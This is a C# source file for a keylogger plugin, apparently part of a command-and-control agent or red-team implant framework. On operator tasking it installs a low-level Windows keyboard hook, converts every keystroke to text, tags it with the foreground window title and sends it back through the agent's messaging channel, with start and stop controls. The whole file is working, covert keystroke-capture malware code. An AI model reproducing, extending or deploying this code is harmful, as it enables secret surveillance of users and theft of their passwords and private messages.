using System.Collections.Concurrent;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.Json.Serialization;
using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;

namespace Agent
{
    internal sealed class KeyloggerOutput
    {
        [JsonPropertyName("action")]
        public string Action { get; set; } = string.Empty;

        [JsonPropertyName("running")]
        public bool Running { get; set; }

        [JsonPropertyName("message")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Message { get; set; }
    }

    [JsonSourceGenerationOptions(WriteIndented = false)]
    [JsonSerializable(typeof(KeyloggerOutput))]
    internal partial class KeyloggerJsonContext : JsonSerializerContext
    {
    }
    public class Keystroke
    {
        public Keystroke(IntPtr hWin, int iKey)
        {
            windowHandle = hWin;
            keyCode = iKey;
        }
        public int keyCode { get; set; }
        public IntPtr windowHandle { get; set; }
        public string GetWindowTitle()
        {
            StringBuilder title = new StringBuilder(256);
            Native.GetWindowText(windowHandle, title, title.Capacity);

            if (title.Length > 0)
            {
                return title.ToString();
            }
            return string.Empty;
        }
    }

    public class Plugin : IPlugin
    {
        private const int StopWaitTimeoutMs = 500;
        public string Name => "keylogger";
        private readonly object _stateLock = new();
        private bool isRunning = false;
        private Task? workerTask;
        public string task_id = String.Empty;
        public CancellationTokenSource? cts;
        private ConcurrentQueue<Keystroke> keyQueue = new ConcurrentQueue<Keystroke>();
        private IMessageManager messageManager { get; set; }

        public Plugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.messageManager = messageManager;
        }
        public async Task Execute(ServerJob job)
        {
            Dictionary<string, string> args = Misc.ConvertJsonStringToDict(job.task.parameters);
            if (!args.TryGetValue("action", out var action) || string.IsNullOrWhiteSpace(action))
            {
                messageManager.WriteError(job.task.id, "Missing required 'action' parameter.", "invalid_arguments");
                return;
            }

            bool isStart = action.Equals("start", StringComparison.OrdinalIgnoreCase);
            bool isStop = action.Equals("stop", StringComparison.OrdinalIgnoreCase);
            if (!isStart && !isStop)
            {
                messageManager.WriteError(job.task.id, $"Invalid action '{action}'. Expected 'start' or 'stop'.", "invalid_action");
                return;
            }

            if (isStop)
            {
                bool wasRunning;
                lock (_stateLock)
                {
                    wasRunning = this.isRunning;
                    if (wasRunning)
                    {
                        try
                        {
                            this.cts?.Cancel();
                        }
                        catch (ObjectDisposedException)
                        {
                        }
                        this.isRunning = false;
                    }
                }

                messageManager.WriteJson(
                    job.task.id,
                    new KeyloggerOutput
                    {
                        Action = "stop",
                        Running = false,
                        Message = wasRunning ? "Tasked to stop." : "Task is not running.",
                    },
                    KeyloggerJsonContext.Default.KeyloggerOutput);
                return;
            }

            Task? pendingTeardown = null;
            lock (_stateLock)
            {
                if (!this.isRunning && this.workerTask is { IsCompleted: false })
                {
                    pendingTeardown = this.workerTask;
                }
            }

            if (pendingTeardown is not null)
            {
                await Task.WhenAny(pendingTeardown, Task.Delay(StopWaitTimeoutMs));
            }

            CancellationTokenSource? localCts = null;
            TaskCompletionSource? startGate = null;
            bool alreadyRunning = false;
            bool stillStopping = false;
            lock (_stateLock)
            {
                if (this.isRunning)
                {
                    alreadyRunning = true;
                }
                else if (this.workerTask is { IsCompleted: false })
                {
                    stillStopping = true;
                }
                else
                {
                    localCts = CancellationTokenSource.CreateLinkedTokenSource(job.cancellationtokensource.Token);
                    startGate = new TaskCompletionSource(TaskCreationOptions.RunContinuationsAsynchronously);
                    this.cts = localCts;
                    this.isRunning = true;
                    CancellationToken token = localCts.Token;
                    string sessionTaskId = job.task.id;
                    TaskCompletionSource gate = startGate;
                    this.workerTask = Task.Run(async () =>
                    {
                        await gate.Task.ConfigureAwait(false);
                        StartKeylogger(sessionTaskId, token, localCts);
                    });
                }
            }

            if (alreadyRunning)
            {
                messageManager.WriteJson(
                    job.task.id,
                    new KeyloggerOutput { Action = "start", Running = true, Message = "Already running." },
                    KeyloggerJsonContext.Default.KeyloggerOutput);
                return;
            }

            if (stillStopping)
            {
                messageManager.WriteError(job.task.id, "Keylogger is still stopping. Please try again shortly.", "stopping");
                return;
            }

            try
            {
                messageManager.WriteNdJson(
                    job.task.id,
                    new KeyloggerOutput { Action = "start", Running = true, Message = "Keylogger started." },
                    KeyloggerJsonContext.Default.KeyloggerOutput,
                    completed: false);
            }
            finally
            {
                startGate?.TrySetResult();
            }
        }
        public bool StartKeylogger(string sessionTaskId)
        {
            CancellationToken token;
            lock (_stateLock)
            {
                token = this.cts?.Token ?? CancellationToken.None;
            }

            return StartKeylogger(sessionTaskId, token, ownedCts: null);
        }

        private bool StartKeylogger(string sessionTaskId, CancellationToken cancellationToken, CancellationTokenSource? ownedCts)
        {
            if (ownedCts is null)
            {
                lock (_stateLock)
                {
                    this.isRunning = true;
                }
            }

            IntPtr hook = IntPtr.Zero;
            Native.HookProc? callback = null;
            try
            {
                if (cancellationToken.IsCancellationRequested)
                {
                    messageManager.WriteNdJson(
                        sessionTaskId,
                        new KeyloggerOutput { Action = "stop", Running = false, Message = "Finished executing." },
                        KeyloggerJsonContext.Default.KeyloggerOutput,
                        completed: true);
                    return true;
                }

                callback = (code, wParam, lParam) => HandleHookCallback(sessionTaskId, code, wParam, lParam);
                using var currentProcess = Process.GetCurrentProcess();
                var module = currentProcess.MainModule?.ModuleName;
                if (string.IsNullOrEmpty(module))
                {
                    messageManager.WriteNdJson(
                        sessionTaskId,
                        new ErrorOutput { Error = "Failed to resolve main module name.", Code = "module_resolve_error" },
                        StructuredOutputJsonContext.Default.ErrorOutput,
                        completed: true,
                        status: "error");
                    return false;
                }

                var moduleHandle = Native.GetModuleHandle(module);
                hook = Native.SetWindowsHookEx(Native.HookType.WH_KEYBOARD_LL, callback, moduleHandle, 0);
                if (hook == IntPtr.Zero)
                {
                    messageManager.WriteNdJson(
                        sessionTaskId,
                        new ErrorOutput { Error = $"Failed to set hook (Win32 error: {Marshal.GetLastWin32Error()}).", Code = "hook_error" },
                        StructuredOutputJsonContext.Default.ErrorOutput,
                        completed: true,
                        status: "error");
                    return false;
                }

                messageManager.WriteEvent(sessionTaskId, "ac", "SetWindowsHookEx keylogger started");

                while (!cancellationToken.IsCancellationRequested)
                {
                    Native.PeekMessage(IntPtr.Zero, IntPtr.Zero, 0x100, 0x109, 0);
                    Thread.Sleep(5);
                }

                GC.KeepAlive(callback);

                messageManager.WriteNdJson(
                    sessionTaskId,
                    new KeyloggerOutput { Action = "stop", Running = false, Message = "Finished executing." },
                    KeyloggerJsonContext.Default.KeyloggerOutput,
                    completed: true);
            }
            catch (Exception ex)
            {
                messageManager.WriteNdJson(
                    sessionTaskId,
                    new ErrorOutput { Error = ex.ToString(), Code = "keylogger_error" },
                    StructuredOutputJsonContext.Default.ErrorOutput,
                    completed: true,
                    status: "error");
                return false;
            }
            finally
            {
                if (hook != IntPtr.Zero)
                {
                    Native.UnhookWindowsHookEx(hook);
                }
                GC.KeepAlive(callback);
                lock (_stateLock)
                {
                    if (ownedCts is null || ReferenceEquals(this.cts, ownedCts))
                    {
                        this.isRunning = false;
                        if (ownedCts is not null)
                        {
                            this.cts = null;
                        }
                    }
                    ownedCts?.Dispose();
                }
            }

            return true;
        }

        private void FlushKeystroke(string sessionTaskId)
        {
            if (this.keyQueue.TryDequeue(out Keystroke? ks))
            {
                string key = ConvertKeyStroke(ks.keyCode);
                messageManager.AddKeystroke(ks.GetWindowTitle(), sessionTaskId, key);
            }
        }

        private string ConvertKeyStroke(int ks)
        {
            string key = string.Empty;
            bool shift = (Native.GetAsyncKeyState(0x10) & 0x8000) != 0;
            bool caps = Console.CapsLock;

            // Check if Key is an alphabet letter
            if (ks > 64 && ks < 91)
            {
                char letter = (char)ks;
                key = (shift | caps)
                    ? letter.ToString()
                    : char.ToLowerInvariant(letter).ToString();
            }
            else
            {
                switch (ks)
                {
                    case 8:
                        key = "<Backspace>";
                        break;
                    case 9:
                        key = "<Tab>";
                        break;
                    case 13:
                        key = "<Enter>";
                        break;
                    case 32:
                        key = "<Space Bar>";
                        break;
                    case 37:
                        key = "<Left>";
                        break;
                    case 38:
                        key = "<Up>";
                        break;
                    case 39:
                        key = "<Right>";
                        break;
                    case 40:
                        key = "<Down>";
                        break;
                    case 45:
                        key = "<Insert>";
                        break;
                    case 46:
                        key = "<Delete>";
                        break;
                    case 48:
                        key = shift ? ")" : "0";
                        break;
                    case 49:
                        key = shift ? "!" : "1";
                        break;
                    case 50:
                        key = shift ? "@" : "2";
                        break;
                    case 51:
                        key = shift ? "#" : "3";
                        break;
                    case 52:
                        key = shift ? "$" : "4";
                        break;
                    case 53:
                        key = shift ? "%" : "5";
                        break;
                    case 54:
                        key = shift ? "^" : "6";
                        break;
                    case 55:
                        key = shift ? "&" : "7";
                        break;
                    case 56:
                        key = shift ? "*" : "8";
                        break;
                    case 57:
                        key = shift ? "(" : "9";
                        break;
                    case 91:
                        key = "<Windows Key>";
                        break;
                    case 92:
                        key = "<Windows Key>";
                        break;
                    case 96:
                    case 97:
                    case 98:
                    case 99:
                    case 100:
                    case 101:
                    case 102:
                    case 103:
                    case 104:
                    case 105:
                        //Convert numpad keypress
                        key = (ks - 96).ToString();
                        break;
                    case 106:
                        key = "*";
                        break;
                    case 107:
                        key = "+";
                        break;
                    case 108:
                        key = "|";
                        break;
                    case 109:
                        key = "-";
                        break;
                    case 110:
                        key = ".";
                        break;
                    case 111:
                        key = "/";
                        break;
                    case 112:
                        key = "<F1>";
                        break;
                    case 113:
                        key = "<F2>";
                        break;
                    case 114:
                        key = "<F3>";
                        break;
                    case 115:
                        key = "<F4>";
                        break;
                    case 116:
                        key = "<F5>";
                        break;
                    case 117:
                        key = "<F6>";
                        break;
                    case 118:
                        key = "<F7>";
                        break;
                    case 119:
                        key = "<F8>";
                        break;
                    case 120:
                        key = "<F9>";
                        break;
                    case 121:
                        key = "<F10>";
                        break;
                    case 122:
                        key = "<F11>";
                        break;
                    case 123:
                        key = "<F12>";
                        break;
                    case 162:
                        key = "<Ctrl>";
                        break;
                    case 163:
                        key = "<Ctrl>";
                        break;
                    case 164:
                        key = "<Alt>";
                        break;
                    case 165:
                        key = "<Alt>";
                        break;
                    case 186:
                        key = shift ? ":" : ";";
                        break;
                    case 187:
                        key = shift ? "+" : "=";
                        break;
                    case 188:
                        key = shift ? "<" : ",";
                        break;
                    case 189:
                        key = shift ? "_" : "-";
                        break;
                    case 190:
                        key = shift ? ">" : ".";
                        break;
                    case 191:
                        key = shift ? "?" : "/";
                        break;
                    case 192:
                        key = shift ? "~" : "`";
                        break;
                    case 219:
                        key = shift ? "{" : "[";
                        break;
                    case 220:
                        key = shift ? "|" : "\\";
                        break;
                    case 221:
                        key = shift ? "}" : "]";
                        break;
                    case 222:
                        key = shift ? "<Double Quote>" : "<Single Quote>";
                        break;
                }
            }

            return key;
        }
        private IntPtr HandleHookCallback(string sessionTaskId, Int32 code, IntPtr wParam, IntPtr lParam)
        {
            if (code >= 0 && (wParam == 0x100 || wParam == 0x104))
            {
                IntPtr hWindow = Native.GetForegroundWindow();
                if (hWindow != IntPtr.Zero)
                {
                    int vKey = Marshal.ReadInt32(lParam);
                    Keystroke ks = new Keystroke(hWindow, vKey);
                    this.keyQueue.Enqueue(ks);
                    FlushKeystroke(sessionTaskId);
                }

            }
            return Native.CallNextHookEx(IntPtr.Zero, code, wParam, lParam);
        }
    }
}